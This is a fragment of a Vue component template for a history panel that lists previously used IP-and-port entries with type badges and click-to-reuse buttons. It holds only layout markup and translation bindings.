        <!-- 历史 -->
        <div class="rounded-lg border border-line bg-app p-3">
          <div class="flex items-center gap-1.5 text-[11.5px] font-medium text-ink-2">
            <History class="size-3.5" />{{ t('rev.historyTitle') }}
          </div>
          <p v-if="isCS" class="mt-2 text-[11px] leading-[1.6] text-ink-3">{{ t('rev.cs.noHistory') }}</p>
          <p v-if="historyError" role="alert" class="mt-2 text-[11px] text-warn">{{ t('rev.historyError') }} {{ historyError }}</p>
          <div v-else-if="history.length === 0 && !isCS" class="mt-2 text-[11px] text-ink-3">{{ t('rev.historyEmpty') }}</div>
          <button
            v-for="h in history"
            :key="h.ip + ':' + h.port + h.type"
            class="mt-1.5 flex w-full items-center gap-2 rounded-md border border-line bg-surface px-2 py-1.5 text-left text-[11.5px] transition-colors hover:border-accent/40"
            @click="useHistory(h)"
          >
            <Play class="size-3 text-ink-3" />
            <span class="font-mono text-ink">{{ h.ip }}:{{ h.port }}</span>
            <span class="flex-1" />
            <Badge tone="muted">{{ h.type }}</Badge>
          </button>
        </div>
      </div>
    </div>
  </div>
</template>
